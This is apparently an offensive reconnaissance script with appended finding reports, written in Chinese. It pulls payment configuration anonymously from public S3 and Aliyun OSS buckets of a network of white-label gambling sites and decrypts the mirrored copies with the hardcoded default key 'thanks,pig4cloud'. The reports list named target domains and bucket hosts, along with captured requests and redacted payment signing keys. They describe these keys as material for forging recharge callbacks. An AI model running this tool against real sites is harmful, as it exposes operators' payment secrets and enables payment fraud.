#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
站点自有 AWS S3 第二静态桶「明文」直返 finance / gohal 配置 —— 零凭据、零解密
=====================================================================
适用面：/hall/api 系白标博彩站群（Go 微服务 + cocos Vite 前端），站点自有双桶镜像

入口（本条 = 桶2）：两种等价域名形态
    A. 区域桶：      https://<随机串>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com
    B. 加速端点：    https://<随机串>-<siteCode>-ppp.s3-accelerate.amazonaws.com
同站对照（桶1，见 kb#795）：
    https://<随机串>-<siteCode>-ppp.oss-accelerate.aliyuncs.com   （AES-128-ECB 密文）

两者是同一份配置的两个桶：
    桶1 = 密文，需 pig4cloud 默认 key b"thanks,pig4cloud" 解密（框架默认值，前端 bundle 硬编码）
    桶2 = 明文 JSON，**不需要任何密钥**
=> 结论：该族的「加密」只是前端读取约定，不是访问控制；两个桶的 ACL 也都是逐对象放行。

前置条件
--------
1) 零账号、零 Cookie、零 token、零签名 query、零 Authorization —— 纯匿名 GET
2) 仅需目标可达（AWS S3 公有对象），无需任何解密库
3) 必须直连出网：requests.Session().trust_env=False；curl 加 --noproxy '*'
   （本机/平台代理会把 200 变成 403/502，这是最常见的假阴性）
4) 桶域名来源（都可静态取得，不必先碰主站业务面）：
   a. 解密任一同族 /cocos/config_data.json 后的 web_bucket_url[] / oss_url[]
   b. 主站前端 bundle: grep -o 'ossDomain[^,]*' index-*.js
   c. 命名规律 https://<随机串>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com

判据（三档分离，缺一不可）
--------------------------
A. 命中档：HTTP 200 + Server: AmazonS3 + Content-Type: application/json
   + x-amz-request-id 在场 + ETag 在场
   + body **直接 json.loads 成功**（无 base64、无 AES、无需任何 key）
   + JSON 含 data.sign_key（或 data.signKey）与 data.payKind.list
B. 同桶随机对象（阴性对照）：403 + Content-Type: application/xml
   + <Error><Code>AccessDenied</Code></Error>
   ⇒ 说明是逐对象 ACL 放行，不是桶级公有读、不是通配
   ★ 与桶1 判据不同：桶1 未知键回 404/310B text/html 的 SPA 回落页（固定 ETag）
C. 打 api_domain 网关同路径：404 / 9B 正文 "Not Found"
   ⇒ 网关侧无该路由，静态件确实只由桶直返

失败常见原因
------------
| 现象                              | 原因 / 处理                                                       |
|-----------------------------------|-------------------------------------------------------------------|
| 403 且 body 是代理页 / 502        | 没直连。加 --noproxy '*' / trust_env=False                        |
| 403 + XML AccessDenied            | 该对象没开放（逐对象 ACL）。换对象或换桶，别据此判定整桶死        |
| 404 / 310B text/html              | 打错到主站前端域（SPA 回落）。桶域名要从 bundle 或 config_data 取 |
| 404 / 9B "Not Found"              | 打到 api_domain 网关。该路由只存在于桶上                          |
| 解出乱码 / 需要 base64 解码        | 你打的是桶1。桶2 是明文，json.loads 即可                          |
| payListV5 的 list 为空            | 正常：匿名态 V5 渠道为空，真值必须从 V4 取                        |
| 扩展路径全 403                    | 正常：本族只有 4 个 finance action + gohal staffAllV3 + config_data 这一精确形态 |
"""
import sys
import json
import requests

OBJS = {
    "/hall/api/finance/payTypeV4/default.json":              "sign_key + payKind.list（真实充值渠道目录）",
    "/hall/api/finance/payListV4/default.json":              "支付大类 + cardIDTypeMap + sign_key",
    "/hall/api/finance/payListV5/default.json":              "匿名态 list 为空，真值取 V4",
    "/hall/api/finance/payCategoryChannelList/default.json": "onlineOrderEffectiveTime / realInfoRule / signKey",
    "/hall/api/gohal/staffAllV3/default.json":               "后台操作员账号（updateBy）+ agentId + 客服工单配置",
    "/cocos/config_data.json":                               "全量域名配置（api/lobby/pay_domain + 双桶 URL）",
}

# 扩展面：同族实测这 8 条全部 403，列在这里是为了做「不是通配」的旁证
EXTRAS = [
    "/cocos/config_data_zh.json",
    "/cocos/config_data_en.json",
    "/cocos/site.json",
    "/hall/api/finance/payTypeSetting/default.json",
    "/hall/api/lobby/finance/getSiteGuaranteeRule/default.json",
    "/hall/api/lobby/finance/getPayFieldOss/default.json",
    "/hall/api/lobby/finance/getBankCurrencyAutoMappingCardNoRule/default.json",
    "/hall/api/lobby/finance/getPayChooseBank/default.json",
]

# config_data.json 在桶2 仍是 base64+AES-128-ECB，用 pig4cloud 默认 key 解（可选依赖）
PIG_KEY = b"thanks,pig4cloud"


def maybe_decrypt(raw: bytes) -> bytes:
    """桶2 的 finance/staffAllV3 是明文；config_data.json 仍是密文。先试明文，失败再解密。"""
    s = raw.strip()
    if s[:1] in (b"{", b"["):
        return s
    try:
        import base64
        from Crypto.Cipher import AES
    except ImportError:
        raise SystemExit("需要 pycryptodome 才能解 config_data.json（finance/staffAllV3 明文不需要）")
    b = s.replace(b"-", b"+").replace(b"_", b"/")
    b += b"=" * (-len(b) % 4)
    ct = base64.b64decode(b, validate=False)
    if not ct or len(ct) % 16:
        return s
    pt = AES.new(PIG_KEY, AES.MODE_ECB).decrypt(ct)
    p = pt[-1]
    if 1 <= p <= 16 and pt[-p:] == bytes([p]) * p:
        pt = pt[:-p]
    return pt


def main(base: str) -> None:
    s = requests.Session()
    s.trust_env = False                      # 关键：绕开本机 http(s)_proxy

    for path, why in OBJS.items():
        r = s.get(base + path, timeout=20)
        hdr = " | ".join(x for x in (
            "Server=%s" % r.headers.get("Server"),
            "ctype=%s" % r.headers.get("Content-Type"),
            "reqid=%s" % r.headers.get("x-amz-request-id"),
            "etag=%s" % r.headers.get("ETag"),
        ) if x and x.split("=", 1)[1] != "None")
        print("\n=== %s  [%d] %dB  (%s)" % (path, r.status_code, len(r.content), why))
        print("    " + hdr)
        if r.status_code != 200:
            print("    ! 非 200，见「失败常见原因」")
            continue
        try:
            j = json.loads(maybe_decrypt(r.content))
        except Exception as e:
            print("    ! 解析失败: %s" % e)
            continue

        d = j.get("data") if isinstance(j.get("data"), dict) else {}
        sk = d.get("sign_key") or d.get("signKey") or j.get("signKey")
        # 密钥原值不入库；复现时自己看响应原文
        print("    siteCode=%s  sign_key=%s" % (
            j.get("siteCode"), ("<%d chars, REDACTED>" % len(sk)) if sk else None))
        print("    body keys=%s" % sorted(j.keys()))

        if isinstance(d.get("payKind"), dict):
            print("    payKind.list=%s" % json.dumps(d["payKind"]["list"], ensure_ascii=False)[:600])
            print("    payTypeCnt=%s" % d["payKind"].get("payTypeCnt"))
        if isinstance(d.get("list"), list):
            print("    data.list=%s" % json.dumps(d["list"], ensure_ascii=False)[:600])
        if isinstance(d.get("cardIDTypeMap"), dict):
            print("    cardIDTypeMap keys=%s" % list(d["cardIDTypeMap"].keys()))
        if isinstance(d.get("question"), list):
            # 后台工单/客服配置：只统计与脱敏，不打印账号原值
            print("    question[%d]，updateBy 出现 %d 次（账号名已隐去）" % (
                len(d["question"]),
                sum(1 for q in d["question"] if isinstance(q, dict) and q.get("updateBy"))))

        for k in ("api_domain", "lobby_domain", "oss_url", "web_bucket_url",
                  "pay_domain", "pay_domain_switch_status", "siteBucketSwitchStatus",
                  "siteCode", "issuedTime"):
            if k in j:
                v = j[k]
                print("    %-26s %s" % (k + ":", ("len=%d" % len(v)) if isinstance(v, list) else v))

    # ---- 阴性对照 A：同桶随机对象 ----
    r = s.get(base + "/cocos/qaRndOssX9.json", timeout=20)
    print("\n[ctrl] 同桶随机对象 -> %s %dB %s" % (
        r.status_code, len(r.content), r.headers.get("Content-Type")))
    print("       期望 403 + application/xml + <Code>AccessDenied</Code>  ⇒ 逐对象 ACL")

    # ---- 阴性对照 B：8 条扩展路径，应全部 403 ----
    for p in EXTRAS:
        r = s.get(base + p, timeout=20)
        print("[ctrl] %-58s -> %s %dB" % (p, r.status_code, len(r.content)))


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    main(sys.argv[1].rstrip("/"))


# =====================================================================
# 实例二：pk177.win / 5r.game 双站双桶（siteCode 2860 / 3120）
# task#194 / finding_id=1416，2026-11-10 16:20–16:24 UTC
# 执行环境：Linux work agent，curl -sk --noproxy '*' + python3(pycryptodome/requests trust_env=False)
# 30+ 发串行间隔 ≥2.2s，全程零凭据只读 GET
# =====================================================================
"""
## 桶清单（同一份配置的四个端点）
pk177（siteCode 2860）
  S3  明文：https://qcquh7-2860-ppp.s3-accelerate.amazonaws.com
  OSS 密文：https://0kxzw8-2860-ppp.oss-accelerate.aliyuncs.com
5r.game（siteCode 3120）
  S3  明文：https://yiq8yg-3120-ppp.s3-accelerate.amazonaws.com
  OSS 密文：https://4c8jen-3120-ppp.oss-accelerate.aliyuncs.com
★ 注意端点形态：本实例是 regionless 的 **s3-accelerate**（无 .ap-east-1 段），
  与实例一的 s3.ap-east-1 区域端点等价，两种都要试。

## 步骤 1：S3 明文直返（无需任何密钥）
GET /hall/api/finance/payTypeV4/default.json HTTP/2
Host: qcquh7-2860-ppp.s3-accelerate.amazonaws.com
User-Agent: Mozilla/5.0 ... Chrome/130.0.0.0
→ HTTP/1.1 200 OK
  Server: AmazonS3
  Content-Type: application/json
  Content-Length: 1348
  ETag: "95f2faba0cde382e0680eda43e85c7be"

body（结构，密钥已脱敏）:
{"code":1,"data":{"payKind":{"id":120082,"list":[
   {"pay_type_name":"JazzCash-Scan code","payplatformid":1380188,"weight":49},
   {"pay_type_name":"Easypaisa-Scan code","payplatformid":1410188,"weight":48}],
   "payTypeCnt":2,"payCurrency":["PKR"]},
   "sign_key":"<REDACTED 43-char, 两站同值>"},
 "siteCode":"2860"}

## 步骤 2：第二站同样明文，且 sign_key 完全相同
GET /hall/api/finance/payTypeV4/default.json HTTP/2
Host: yiq8yg-3120-ppp.s3-accelerate.amazonaws.com
→ 200 / 1348B / ETag "a6a5e4d955850eedee1b2dc1384ebc1c"
  siteCode=3120，sign_key 与 pk177 **逐字节相同**，
  payplatformid 同为 1380188 / 1410188
★ 跨站同密钥：这是「同一运营方」的硬证据，也意味着一把密钥覆盖整个站群

## 步骤 3：OSS 桶为同配置密文镜像（等同无保护）
GET /hall/api/finance/payTypeV4/default.json HTTP/2
Host: 0kxzw8-2860-ppp.oss-accelerate.aliyuncs.com
→ 200 / Server: AliyunOSS / x-oss-object-type: Normal
  x-oss-request-id: 6AF344B75378B0C1CDA3FAFC / 1816B 密文
AES-128-ECB(key=b"thanks,pig4cloud") 解密后与步骤 1 明文除 time 字段外逐字节相同
（9 组比对：pk177/5r 的 payTypeV4、payListV4、payCategoryChannelList、payListV5、
  config_data.json 全部 True）⇒ 双桶确实是同一份配置的镜像

## 步骤 4：阴性对照（排除桶级通配 / 伪造 200）
· S3 桶随机对象 /cocos/qaRndOssX9K7.json
  → 403 / application/xml
    <Error><Code>AccessDenied</Code><Message>Access Denied</Message>
    <RequestId>XC6KPXRECPAJNCYP</RequestId></Error>
· S3 ?list-type=2 列桶 → 403 XML ⇒ 逐对象 ACL，非桶级公有读
· OSS 桶随机对象 → 404 / 310B / text/html / ETag "EFC88B8CF48643A977DEE8EBEE5AAE3E"
  （body md5 同值，SPA 回落页）⇒ 对象级差异化
· 扩展路径 payTypeSetting/default.json、cocos/site.json → S3 桶 403 XML
· 网关同路径 https://js.pk177.win/hall/api/finance/payTypeV4/default.json
  → 200 但仅 125B {"msg":"Failed to obtain server, please try again(error: a109ae03836d1ab9)",
    "code":0,"err_code":41000}，与随机 action 同形状
  ⇒ 静态件只由桶直返，不经网关路由

## 步骤 5：config_data.json（同桶，密文）解出的站点级事实
pk177：api_domain=[js.pk177.win, a771kp.pk177.vip, fast.pk177.win, jsd.pk177.win]、
       web_bucket_url=[0kxzw8-2860-ppp.oss-accelerate..., qcquh7-2860-ppp.s3-accelerate...]、
       pay_domain=[]、pay_domain_switch_status=1、siteCode=2860
5r   ：siteCode=3120、web_bucket_url=[4c8jen-3120-ppp.oss-accelerate..., yiq8yg-3120-ppp.s3-accelerate...]
两站 commonOssBucket=sweykpro.pubs3static.com、logReportUrl 3 条、
tg_domain{botId:7972461870} 完全相同 ⇒ 同一运营方

## 步骤 6：payCategoryChannelList
{"channelAllocDimension":1,"onlineOrderEffectiveTime":600,"realInfoRule":1,
 "signKey":"<REDACTED，两站同值>"}
★ onlineOrderEffectiveTime=600s 是订单有效期，配合 sign_key/payplatformid
  即可组装下游「充值建单 / 回调签名」语料

## 影响与边界
sign_key 为站点级支付签名密钥（两站共用），配合 payplatformid
（JazzCash 1380188 / Easypaisa 1410188）、charge_rate、订单有效期 600s，
可直接用于下游「充值回调签名伪造 / 建单」链路的密钥与参数准备。
本条仅证泄露与两站同密钥，**未据此伪造回调、未建单、未改余额**。

## 证伪条件（三项全反向才算成立）
① 同桶随机对象返回 200 且正文非 AccessDenied；
② OSS 解密结果与 S3 明文不一致；
③ 两站 sign_key 不同值。

## 产物
/root/artex/data/tasks/194/i63621/raw/（全部 .json/.hdr 原始回执）+ dec.py，可逐发重放
"""

# =====================================================================
# 实例三：siteCode 1522（task#247 / finding_id=3228，2026-11-12 20:25–20:30 UTC）
# 目标主站：https://xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn
# 执行环境：ARTEX 执行节点 Linux，python3.13 + pycryptodome 4.4.0 + curl，串行 ≥2s，零账号零 Cookie
# 关键增量：gohal staffAllV3 也是桶上静态件（明文），且 s3.ap-east-1 区域端点形态同样开放
# =====================================================================
"""
## 桶域名来源（先解本站 config_data.json）
GET /cocos/config_data.json HTTP/2
Host: <主站中文域名>
→ 200 / content-type: application/json / content-length: 6528
  x-oss-request-id: 6AF620B92E3907353413E9CD
  x-oss-object-type: Normal
  etag: "DCEB60A4EE5C38DFAAA6EE2C88AE1BC6"      ← == 本地 md5sum 正文，对象级静态件
base64 → AES-128-ECB(b"thanks,pig4cloud") → 去 PKCS7(pad=4) → 4892B JSON
siteCode=1522, issuedTime=2026-11-11 15:00:04
web_bucket_url = [
  "https://8tbujn-1522-ppp.oss-accelerate.aliyuncs.com/cocos/config_data.json",
  "https://54bxcm-1522-ppp.s3.ap-east-1.amazonaws.com/cocos/config_data.json"
]

## S3 侧四件明文（零凭据，无需解密）
GET /hall/api/finance/payCategoryChannelList/default.json
Host: 54bxcm-1522-ppp.s3.ap-east-1.amazonaws.com
→ 200 / Server: AmazonS3 / Content-Type: application/json / 175B
{"code":1,"data":{"channelAllocDimension":1,"onlineOrderEffectiveTime":1800,
 "realInfoRule":1,"signKey":"<REDACTED 43 chars>"},"siteCode":"1522","time":1794246537}

GET /hall/api/finance/payTypeV4/default.json → 200 / 5733B
  data.sign_key 与上条 signKey 同值；payKind.name=在线存款、payTypeCnt=11、
  payCurrency=["CNY"]、charge_rate="3%"

GET /hall/api/finance/payListV4/default.json → 200 / 1369B
  cardIDTypeMap: ARS / CLP / COP / PEN / XOF 各国证件类型映射
  data.list: 充值渠道（id=120082 在线存款 / K豆钱包）

GET /hall/api/gohal/staffAllV3/default.json → 200 / 14020B      ← 本条新增面
  data.customer + data.question[]：同一后台操作员账号名在 19 处 updateBy 重复出现、
  agentId=12345、客服外链 key（已脱敏）
  ★ 该对象不在 finance 四件里，需单独枚举；它把「后台账号面基线」也交出来了

## OSS 侧为同配置密文镜像（同钥可解，密钥非每站独立）
GET /hall/api/finance/payTypeV4/default.json
Host: 8tbujn-1522-ppp.oss-accelerate.aliyuncs.com
→ 200 / Server: AliyunOSS / x-oss-object-type: Normal
  ETag: "BEA80BEC9A386446FAA35EBB51758E55" / 7660B base64 密文
AES-128-ECB(b"thanks,pig4cloud") 解四件：
  payCategoryChannelList  ct=176  → pt=175   （与 S3 版逐字节一致）
  payTypeV4               ct=5744 → pt=5733
  payListV4               ct=1376 → pt=1369
  staffAllV3              ct=14032→ pt=14020

## 阴性对照（本条边界，必须照抄结论口径）
· OSS GET /?prefix=&max-keys=5 → HTTP 200 但 452322B lobby SPA HTML
  （data-template-type=lobby，静态网站托管 index 文档，**不是列举**）
· S3  GET /?max-keys=5 → HTTP 403 <Error><Code>AccessDenied</Code></Error>
⇒ 两侧桶级列举均不可用，逐对象 ACL；结论严格限于已知对象键，
  **不得声称可一键拖全桶**

## 同运营方判据
commonOssBucket=https://sweykpro.pubs3static.com
commonOssDomain=["https://pubsgppp.c1oudfront.com"]
tg_domain.botId=7972461870
三项与 pk177.win(2860) / 5r.game(3120) 完全相同 ⇒ 同运营方同模板
"""